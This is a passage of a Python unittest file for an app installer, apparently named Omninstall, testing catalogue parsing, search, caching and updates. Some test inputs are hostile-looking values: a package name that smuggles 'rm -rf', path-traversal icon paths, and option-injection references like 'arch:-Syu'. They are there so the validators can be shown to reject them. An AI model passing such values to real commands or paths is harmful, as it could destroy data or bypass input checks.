                    ("Mozilla.Firefox", "Mozilla Firefox (en-US)", "firefox", "130", "browser", "web-browser"), ("Google.Chrome", "Google Chrome", "chrome", "131", "browser"), ("X.Y", "(x64)", None, "1"))
        rows = self.g.windows(self.d / "winget.db")
        self.assertEqual([r[0] for r in rows], ["Google.Chrome", "Mozilla.Firefox", "Some.Tool", "Zed.Zed", "X.Y"])   # the well known, the ones with a short name and the rest; one Firefox and not a hundred
        self.assertEqual(rows[1][1:], ["Mozilla Firefox", "firefox", "130", ["internet"]])
        self.assertEqual(rows[-1][1], "(x64)")                                                                          # a name is never left empty

    def test_lista_de_android(self):
        apps = [{"packageName": "org.x.vieja", "name": "Vieja", "summary": "Old", "icon": "org.x.vieja.1.png", "lastUpdated": 1, "categories": ["Games"]},
                {"packageName": "org.x.nueva", "lastUpdated": 9, "localized": {"en-US": {"name": "Nueva", "summary": "Music\n player", "icon": "icon_a=.png"}, "es-ES": {"summary": "Música"}}, "categories": ["Multimedia"]},
                {"packageName": "org.schabi.newpipe", "name": "NewPipe", "lastUpdated": 0}, {"packageName": "org.x; rm -rf", "name": "Mala"}, {"packageName": "org.x.icono", "name": "I", "icon": "../../x.png"}]
        raw = make_zip(self.d / "i.jar", {"index-v1.json": json.dumps({"apps": apps}).encode()}).read_bytes()
        rows = {r[0]: r for r in self.g.android(raw)}
        self.assertEqual(list(rows), ["org.schabi.newpipe", "org.x.nueva", "org.x.vieja", "org.x.icono"])
        self.assertEqual(rows["org.x.nueva"][1:], ["Nueva", "Música", "Music player", "org.x.nueva/en-US/icon_a=.png", ["media"]])
        self.assertEqual((rows["org.x.vieja"][4], rows["org.x.icono"][4]), ("icons-640/org.x.vieja.1.png", ""))
        self.swap(self.g, LIMIT=10)
        self.assertRaises(ValueError, self.g.android, raw)

    def test_lista_de_mac(self):
        """What cannot work in the macOS that Omninstall sets up does not come out: only for Apple's processor, or for a later macOS."""
        one = lambda token, **k: {"token": token, "name": [token.title()], "desc": "Web browser", "url": "https://x.example/a.dmg", "homepage": "https://x.example/", "artifacts": [{"app": ["A.app"]}], **k}
        arm = {"depends_on": {"arch": [{"type": "arm", "bits": 64}]}}
        casks = [one("poco"), one("mucho"), one("solo-arm", **arm), one("arm-y-intel", **arm, variations={"sonoma": {"url": "https://x.example/i.dmg"}}), one("nuevo", depends_on={"macos": {">=": ["26"]}}),
                 one("viejo", depends_on={"macos": {">=": ["10.15"]}}), one("font-a"), one("a@beta"), one("retirada", disabled=True), one("sin-https", url="http://x.example/a.dmg"), one("orden", artifacts=[{"binary": ["a"]}]), one("--opcion")]
        used = {"items": [{"cask": "mucho", "count": "1,234"}, {"cask": "poco", "count": "5"}]}
        rows = self.g.apple(json.dumps(used).encode() + b"\n" + json.dumps(casks).encode())
        self.assertEqual([r[0] for r in rows], ["mucho", "poco", "arm-y-intel", "viejo"])
        self.assertEqual(rows[0][1:], ["Mucho", "Web browser", ["internet"], "https://x.example/"])

    def test_listas_de_linux_y_appimage(self):
        hit = lambda i, **k: {"app_id": i, "name": i.rsplit(".", 1)[-1], "summary": "S", "icon": "https://dl.flathub.org/i.png", "main_categories": ["Game"], "verification_verified": "true", "arches": ["x86_64"], **k}
        rows = self.g.linux(json.dumps([{"hits": [hit("org.a.Uno"), hit("org.a.Dos", main_categories="audiovideo", icon="http://x/i.png", verification_verified=False)]}, {"hits": [hit("org.a.Uno"), hit("a;b.c.d"), hit("solo")]}]))
        self.assertEqual(rows, [["org.a.Uno", "Uno", "S", "https://dl.flathub.org/i.png", ["games"], True, ["x86_64"]], ["org.a.Dos", "Dos", "S", "", ["media"], False, ["x86_64"]]])
        git = lambda u: [{"type": "GitHub", "url": u}, {"type": "Download", "url": "https://x.example"}]
        feed = {"items": [{"name": "Mi_App", "description": "<b>Audio</b> editor", "links": git("a/mi-app"), "icons": ["Mi App/128.png"]}, {"name": "B", "links": git("../x"), "icons": None}, {"name": "C", "links": None},
                          {"name": "D", "links": git("d/d"), "icons": ["../../x.png"], "categories": None}]}
        rows = self.g.appimage(json.dumps(feed))
        self.assertEqual([(r[0], r[1], r[3]) for r in rows], [("a/mi-app", "Mi App", "Mi%20App/128.png"), ("d/d", "D", "")])
        self.assertEqual((rows[0][2], rows[0][4]), ("Audio editor", ["media"]))

    def test_catalogo_en_su_proceso_y_en_disco(self):
        """The list is made by a process apart (gzip and all), kept for a week, and one that makes no sense does not replace it."""
        import gzip
        cask = lambda t: {"token": t, "name": [t], "desc": "", "url": "https://x.example/a.dmg", "artifacts": [{"pkg": ["a.pkg"]}]}
        raw, asked = json.dumps({"items": []}).encode() + b"\n" + gzip.compress(json.dumps([cask("a"), cask("b")]).encode()), []
        self.swap(self.c, RAW={"apple": lambda: asked.append(1) or raw})
        self.assertEqual([r[0] for r in self.c.rows("apple")], ["a", "b"])
        self.assertEqual([r[0] for r in self.c.rows("apple")], ["a", "b"])
        self.assertEqual(len(asked), 1)
        f = next(self.d.glob("catalog-apple-*.json"))
        os.utime(f, (1, 1))
        self.swap(self.c, RAW={"apple": lambda: asked.append(1) or b"<html>"})
        self.assertEqual(len(self.c.rows("apple")), 2)
        self.assertEqual(len(self.c.rows("apple")), 2)
        self.assertEqual(len(asked), 2)                                                     # and it is not tried again in every page
        self.assertEqual(sorted(p.name for p in self.d.iterdir() if p.name.startswith("catalog")), [f.name])
        f.unlink()
        self.assertIn("formato", self.fails(self.c.rows, "apple").text["es"])
        code = (ROOT / "backend/catalog.py").read_text()
        self.assertIn('"-I", "-B"', code)                                                   # nothing of the current folder is imported

    # --- the same app, made for Linux
    def test_la_misma_app_para_linux(self):
        self.lists()
        for kind, wid, name, site, want in (
                ("windows", "Audacity.Audacity", "Audacity", "", "org.audacityteam.Audacity"), ("windows", "OBSProject.OBSStudio", "OBS Studio", "", "com.obsproject.Studio"),
                ("apple", "audacity", "Audacity", "https://www.audacityteam.org/", "org.audacityteam.Audacity"), ("apple", "obs", "OBS", "https://obsproject.com/", "com.obsproject.Studio"),
                ("windows", "Byron.dua-cli", "dua-cli", "", None), ("windows", "Loop.Loop", "Loop", "", None), ("apple", "dolphin", "Dolphin", "https://dolphin-emu.org/", None),
                ("windows", "Chip.Chipapp", "Chipapp", "", None)):
            got = self.c.twins(kind, wid, name, site)
            self.assertEqual(got[0][0] if got else None, want, (kind, wid))

    def test_sin_flathub_la_lista_sale_igual(self):
        asked = []
        def no(what):
            asked.append(what)
            raise core.OmninstallError("sin red", "no network")
        self.swap(self.c, rows=no)
        for _ in range(5):
            self.assertEqual(self.c.twins("windows", "Audacity.Audacity", "Audacity"), [])
        self.assertEqual(asked, ["linux"])                                                   # one failed download for the whole page

    # --- the store
    def test_tienda_por_paginas(self):
        many = [[f"Maker{i}.App{i}", f"App número {i}", "", "1", ["games"] if i % 2 else []] for i in range(100)]
        self.lists(windows=[["Audacity.Audacity", "Audacity", "audacity", "3", ["media"]], ["Notion.Notion", "Notion", "", "4", ["office"]], *many],
                   android=[["com.aurora.store", "Aurora Store", "a", "a", "", ["tools"]], ["org.x.y", "Y", "es", "en", "org.x.y/en-US/i.png", []]])
        d = store.browse("windows")
        self.assertEqual((d["total"], d["pages"], d["page"]), (102, 3, 1))
        cards = {c["name"]: c for c in d["results"]}
        self.assertEqual((cards["Audacity"]["refs"], cards["Audacity"]["sources"]), (["flatpak:org.audacityteam.Audacity", "winget:Audacity.Audacity"], ["flathub", "winget"]))
        self.assertEqual(cards["Notion"]["refs"], ["web:notion", "winget:Notion.Notion"])
        self.assertEqual(d["results"][0]["refs"], ["special:office"])                         # Omninstall's own go first, and only in the first page
        self.assertEqual((len(store.browse("windows", page=2)["results"]), store.browse("windows", page=99)["page"], store.browse("windows", page=-1)["page"]), (48, 3, 1))
        self.assertEqual([store.browse("windows", "games")[k] for k in ("total", "pages")], [50, 2])
        self.assertEqual([c["name"] for c in store.browse("android")["results"]].count("Aurora Store"), 1)
        self.assertNotIn("Chipapp", [c["name"] for c in store.browse("linux")["results"]])    # not for this processor
        for bad in (("ios",), ("",), ("windows", "nada"), ("windows", "apple")):
            self.fails(store.browse, *bad)

    def test_catalogo_por_la_api(self):
        self.lists(apple=[["obs", "OBS", "Recorder", ["media"], "https://obsproject.com/"], ["mia", "Mía", "", [], ""]])
        self.swap(uninstaller, _cache={"at": 0, "data": {"omninstall": [], "pc": []}}, _have={})
        d = server.api_catalog(None, {"os": "apple", "page": "1", "wait": "1"})
        self.assertTrue(d["ready"])
        self.assertEqual([c["refs"][0] for c in d["results"]][-2:], ["flatpak:com.obsproject.Studio", "cask:mia"])
        for page in ("x", "-1", "9" * 40, ""):
            self.assertEqual(server.api_catalog(None, {"os": "apple", "page": page})["page"], 1, page)
        self.fails(server.api_catalog, None, {"os": "../x"})
        self.fails(server.api_search, None, {"q": "obs", "os": "ios"})
        self.assertIn("GET /api/catalog", server.API)

    def test_referencias_malas(self):
        for ref in ("cask:../x", "cask:-x", "cask:A", "snap:--classic", "snap:a/b", "snap:A", "arch:-Syu", "arch:a b", "github:../x", "github:a", "winget:--x"):
            self.fails(store.routes_for, [ref], "x")
        ids = [r.id for r in store.routes_for(["cask:obs"], "OBS")]
        self.assertEqual(sorted(ids), ["darling", "macvm"])
        both = store.routes_for(["flatpak:com.obsproject.Studio", "cask:obs"], "OBS")
        self.assertEqual({r.level for r in both if r.id in ("darling", "macvm")}, {"manual"})   # the one made for this Linux first
        self.assertEqual(store.routes_for(["arch:yazi"], "yazi")[0].id, "arch")

    # --- searching
    def test_segunda_busqueda_solo_si_falta(self):
        """Snap, AppImage, Arch and Mac are asked only when nothing made for Linux is called that."""
        asked, there = [], [{"name": "Kdenlive", "summary": core.T("x", "x"), "refs": ["flatpak:org.kde.kdenlive"], "source": "flathub"}]
        def source(name, gives=()):
            return lambda q: asked.append(name) or [dict(r) for r in gives]
        self.swap(store, SOURCES={"flathub": source("flathub", there), "winget": source("winget")}, MORE={k: source(k) for k in store.MORE})
        store.search("kdenlive")
        self.assertEqual(asked, ["flathub", "winget"])
        asked.clear()
        store.search("rarisima")
        self.assertEqual(set(asked), {"flathub", "winget", "snap", "appimage", "arch", "cask"})
        asked.clear()
        store.search("rarisima", system="apple")
        self.assertEqual(asked, ["cask"])
        asked.clear()
        store.search("rarisima", system="linux")
        self.assertEqual(set(asked), {"flathub", "snap", "appimage", "arch"})
        self.fails(store.search, "x y", system="ios")

    def test_de_donde_salen_snap_arch_y_appimage(self):
        snap = lambda n, conf="strict", who="verified": {"name": n, "snap": {"title": n.title(), "summary": "s", "publisher": {"validation": who}, "media": [{"type": "icon", "url": "https://x.example/i.png"}]}, "revision": {"confinement": conf}}
        self.swap(store, which=lambda *a: "/usr/bin/snap", fetch_json=lambda *a, **k: {"results": [snap("bueno"), snap("clasico", "classic"), snap("nadie", who="unproven"), snap("--raro"), snap("estrella", who="starred")]})
        self.assertEqual([r["refs"] for r in store.search_snap("x")], [["snap:bueno"], ["snap:estrella"]])
        self.swap(store, which=lambda *a: None)
        self.assertEqual(store.search_snap("x"), [])
        arch = lambda n, repo="extra": {"pkgname": n, "repo": repo, "pkgdesc": "d"}
        self.swap(store, ARCH="x86_64", pm=lambda: types.SimpleNamespace(name="apt"), fetch_json=lambda *a, **k: {"results": [arch("yazi-git-extra"), arch("yazi"), arch("yazi-prueba", "extra-testing"), arch("otra")]})
        self.assertEqual([r["refs"] for r in store.search_arch("yazi")], [["arch:yazi"], ["arch:yazi-git-extra"]])
        self.lists(appimage=[["kde/otra", "Otra", "", "", []], ["a/kdenapp", "Kdenapp", "", "K/i.png", []]])
        self.assertEqual([(r["refs"], r["icon"]) for r in store.search_appimage("kde")], [(["github:a/kdenapp"], "https://appimage.github.io/database/K/i.png")])   # its owner is not its name

    def test_un_paquete_no_es_la_pagina_del_mismo_nombre(self):
        """Debian's «notion» arranges windows: it is not the website of that name, and must not be offered as another way of getting it."""
        self.swap(store, SOURCES={"native": lambda q: [{"name": "notion", "summary": core.T("x", "x"), "refs": ["native:notion"], "source": "apt"}]}, MORE={})
        got = [r["refs"] for r in store.search("notion")["results"]]
        self.assertIn(["web:notion"], got)
        self.assertIn(["native:notion"], got)

    # --- newer versions of what Omninstall brought
    def test_recuerda_de_donde_vino(self):
        def put(ctx):
            core.came_from("github:a/b", "v1", "best")
            core.Registry.put("app.b", name="B", kind="appimage")
            core.Registry.put("flatpak.org.motor", name="Motor", kind="flatpak")
            core.Registry.put("native.lib", name="lib", kind="native")
        job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=put)])
        job.meta = {"description": "d"}
        self.assertTrue(job.execute(), job.error)
        apps = core.Registry.all()
        self.assertEqual((apps["app.b"]["source"], apps["app.b"]["description"]), ({"ref": "github:a/b", "mark": "v1", "route": "best"}, "d"))
        self.assertFalse([i for i in ("flatpak.org.motor", "native.lib") if apps[i].get("source")])   # what it needed belongs to others
        core.came_from("x", "y", "z")                                                                    # outside a job: nothing to write down

    def test_una_version_concreta_no_se_cambia(self):
        """From the link of one version: that one was wanted, and nobody offers another."""
        files = lambda v: [{"name": f"b-{v}-{system.ARCH}.{x}", "browser_download_url": f"https://github.com/a/b/releases/download/v{v}/b-{v}-{system.ARCH}.{x}", "digest": "sha256:" + "0" * 64} for x in ("tar.gz", "AppImage")]
        self.swap(links, release=lambda repo, want=None: ("v" + (want or "1.3").lstrip("v"), files((want or "1.3").lstrip("v"))))
        self.assertEqual({r.source for r in links.github_routes("a/b", "v1.2")[1]}, {None})
        ways = {r.source[2] for r in links.github_routes("a/b")[1]}
        self.assertEqual(ways, {f"b-#-{links.same_file(system.ARCH)}.tar.gz", f"b-#-{links.same_file(system.ARCH)}.AppImage", "build"})
        for way in ways:   # a new version of that same file, not of the one that goes first
            src = {"ref": "github:a/b", "mark": "v1.2", "route": way}
            self.assertEqual((store.latest(src, "B"), store.again(src, "B").source[2]), (("v1.3", "1.3"), way))
        self.assertIsNone(store.latest({"ref": "github:a/b", "mark": "v1.2", "route": "b-#.deb"}, "B"))   # no longer published like that
        self.assertEqual(links.same_file("app-1.2.3-x86_64.AppImage"), links.same_file("app-1.3-x86_64.AppImage"))
        self.assertNotEqual(links.same_file("app-1.2-arm64.deb"), links.same_file("app-1.2-amd64.deb"))
        self.assertNotEqual(links.same_file("app-cli-1.2.deb"), links.same_file("app-1.2.deb"))

    def test_versiones_nuevas_de_lo_nuestro(self):
        self.winget(("A.B", "Programa B", None, "2.0"), ("A.Igual", "Igual", None, "1"))
        src = lambda ref, mark, route: {"ref": ref, "mark": mark, "route": route}
        set_registry({"wine.b": {"id": "wine.b", "name": "Programa B", "kind": "wine", "version": "1.0", "source": src("winget:A.B", "1.0", "winget")},
                      "wine.i": {"id": "wine.i", "name": "Igual", "kind": "wine", "version": "1", "source": src("winget:A.Igual", "1", "winget")},
                      "wine.r": {"id": "wine.r", "name": "Retirada", "kind": "wine", "source": src("winget:A.Nada", "1", "winget")},
                      "wine.m": {"id": "wine.m", "name": "Rota", "kind": "wine", "source": {"ref": "x"}},
                      "apk.x": {"id": "apk.x", "name": "X", "kind": "apk", "version": "0.1", "source": src("fdroid:org.x", "5", "starter")},
                      "mac.y": {"id": "mac.y", "name": "Y", "kind": "darling", "version": "1", "source": src("cask:y", "1,9", "darling")},
                      "file.z": {"id": "file.z", "name": "De un archivo", "kind": "appimage"}})
        def web(url, **k):
            return {"suggestedVersionCode": 7, "packages": [{"versionCode": 7, "versionName": "0.7"}]} if "f-droid" in url else {"version": "2,10"}
        self.swap(store, fetch_json=web)
        got = {x["id"]: (x["old"], x["new"]) for x in self.u.mine()}
        self.assertEqual(got, {"wine.b": ("1.0", "2.0"), "apk.x": ("0.1", "0.7"), "mac.y": ("1", "2")})
        self.swap(self.u, pm=lambda: types.SimpleNamespace(name="apt", updates=lambda: []), flatpak_updates=lambda: [], snap_updates=lambda: [])
        d = self.u.updates()
        self.assertEqual((len(d["apps"]), d["total"]), (3, 3))

    def test_actualizar_una_app(self):
        """The same way of installing it, in its own job, with it closed; what was known of it stays."""
        self.winget(("A.B", "Programa B", None, "2.0"))
        set_registry({"wine.b": {"id": "wine.b", "name": "B", "kind": "wine", "version": "1.0", "prefix": str(self.d), "publisher": "Casa", "source": {"ref": "winget:A.B", "mark": "1.0", "route": "winget"}},
                      "file.z": {"id": "file.z", "name": "Z", "kind": "appimage"}})
        opts, ran, open_ = [], [], [True]
        way = types.SimpleNamespace(id="winget", why=None, build=lambda o: opts.append(o) or [core.Step(core.T("x", "x"), fn=lambda ctx: ran.append(1))])
        self.swap(store, routes_for=lambda refs, name="": [way])
        self.swap(jail, alive=lambda p: open_[0])
        job = self.u.renew_job("wine.b")
        self.assertEqual((opts, job.meta), ([{"renew": True}], {"publisher": "Casa", "version": "2.0"}))
        self.assertFalse(job.execute())
        self.assertIn("Cierra B", job.error["es"])
        self.assertEqual(ran, [])
        open_[0] = False
        self.assertTrue(self.u.renew_job("wine.b").execute())
        self.assertEqual(ran, [1])
        self.fails(self.u.renew_job, "file.z")
        self.fails(self.u.renew_job, "../x")
        way.why = core.T("No", "No")
        self.assertIn("ya no se publica", self.fails(self.u.renew_job, "wine.b").text["es"])

    def test_actualizar_una_app_por_la_api(self):
        seen = []
        self.swap(self.u, renew_job=lambda i: seen.append(i) or core.Job(core.T(i, i), []))
        self.swap(server, QUEUE=types.SimpleNamespace(jobs={}, add=lambda j: j))
        for body in ({"app": "wine.b"}, {}):
            server.api_update_all(types.SimpleNamespace(body=lambda body=body: body), {})
        self.assertEqual(seen, ["wine.b"])

    def test_marca_lo_instalado_por_su_origen(self):
        """A Windows or Mac app of the store has its tick because the registry says where it came from, whatever its name is."""
        set_registry({"wine.b": {"id": "wine.b", "name": "Otro nombre", "kind": "wine", "source": {"ref": "winget:A.B", "mark": "1", "route": "winget"}}})
        self.swap(uninstaller, _cache={"at": 0, "data": {}}, _have={})
        got = uninstaller.mark([{"name": "Programa B", "refs": ["winget:A.B"]}, {"name": "C", "refs": ["winget:A.C"]}])
        self.assertEqual([r["have"] for r in got], ["omninstall:wine.b", None])

    def test_un_deb_de_un_archivo_recuerda_su_origen(self):
        ctx = Ctx()
        ctx.source = {"ref": "github:a/b", "mark": "1", "route": "b-#.deb"}
        for file in (True, False):   # from a repository, the system itself looks for its next version
            linux.native_register("b", "B", file=file).fn(ctx)
            self.assertEqual(core.Registry.all()["native.b"].get("source"), ctx.source if file else None)

    @unittest.skipUnless(shutil.which("dpkg"), "dpkg")
    def test_un_deb_mas_viejo_que_el_que_hay(self):
        """It is said before anything starts, and in your language (apt refused it at the end, in English)."""
        apt = types.SimpleNamespace(name="apt", native=".deb", t={"file": ["x"]}, version=lambda pkg: "2.0.0-1")
        self.swap(linux, pm=lambda: apt, immutable=lambda: False)
        for name, version, no in (("a", "1.18.0", True), ("a", "2.0.0-1", False), ("a", "2:1.0", False), ("a", "--help", False), ("--help", "1.0", False)):
            card = {"kind": "deb", "name": name, "version": version, "arch": "amd64", "extra": {"package": name}, "path": "/x.deb", "sha256": "0" * 64}
            why = linux.routes(card)[0].why
            self.assertEqual(bool(why), no, (name, version))
            if no:
                self.assertIn("más nueva (2.0.0-1)", why["es"])

    def test_la_carpeta_compartida_de_macos(self):
        """macOS does not show it by itself: it says what to type, and only there."""
        import windows
        self.swap(windows, launch=lambda argv: None, desktop_entry=lambda *a, **k: self.d / "x.desktop", oci=lambda: "podman")
        for label, there in (("macOS", True), ("Windows", False)):
            ctx = Ctx()
            fn = windows.vm_steps(None, label=label)[-1].fn
            dict(zip(fn.__code__.co_freevars, (c.cell_contents for c in fn.__closure__)))["mine"].update(port=1)   # «start» puts it there
            fn(ctx)
            self.assertEqual("mount_9p" in ctx.result["message"]["es"] and "mount_9p" in ctx.result["message"]["en"], there)

    def test_los_contenedores_tambien_se_actualizan(self):
        set_registry({"box.a": {"id": "box.a", "name": "A", "kind": "box", "box": "omninstall-arch"}, "box.b": {"id": "box.b", "name": "B", "kind": "box", "box": "omninstall-arch"}})
        self.assertEqual([s.argv for s in self.u.update_steps() if s.argv and s.argv[0] == "distrobox"], [["distrobox", "upgrade", "omninstall-arch"]])

    def test_catalogo_en_la_terminal(self):
        self.lists(apple=[["obs", "OBS", "Recorder", ["media"], ""], ["mia", "Mía", "", ["games"], ""]])
        cli = load_cli()
        with contextlib.redirect_stdout(io.StringIO()) as o:
            cli.cmd_catalog(["mac", "games"])
        self.assertIn("Mía", o.getvalue())
        self.assertNotIn("OBS", o.getvalue())
        with contextlib.redirect_stdout(io.StringIO()) as o:
            cli.cmd_catalog(["mac"])   # Omninstall's own picks go first: they carry no source
        self.assertRegex(o.getvalue(), r"macOS +Omninstall [\s\S]*OBS")
        for bad in ([], ["ios"], ["mac", "nada"]):
            self.fails(cli.cmd_catalog, bad)

    def test_actualizar_en_la_terminal(self):
        """One that fails does not stop the others, and the order says that something failed."""
        cli, ran = load_cli(), []
        def renew(i):
            if i == "a":
                raise core.OmninstallError("rota", "broken")
            return core.Job(core.T(i, i), [core.Step(core.T("x", "x"), fn=lambda ctx: ran.append(i))])
        self.swap(self.u, mine=lambda: [{"id": i, "name": i, "old": "1", "new": "2"} for i in "ab"], renew_job=renew, update_steps=lambda: [])
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()) as e:
            self.assertTrue(cli.cmd_update([]))
        self.assertEqual(ran, ["b"])
        self.assertTrue("rota" in e.getvalue() or "broken" in e.getvalue())


if __name__ == "__main__":
    unittest.main(verbosity=1)
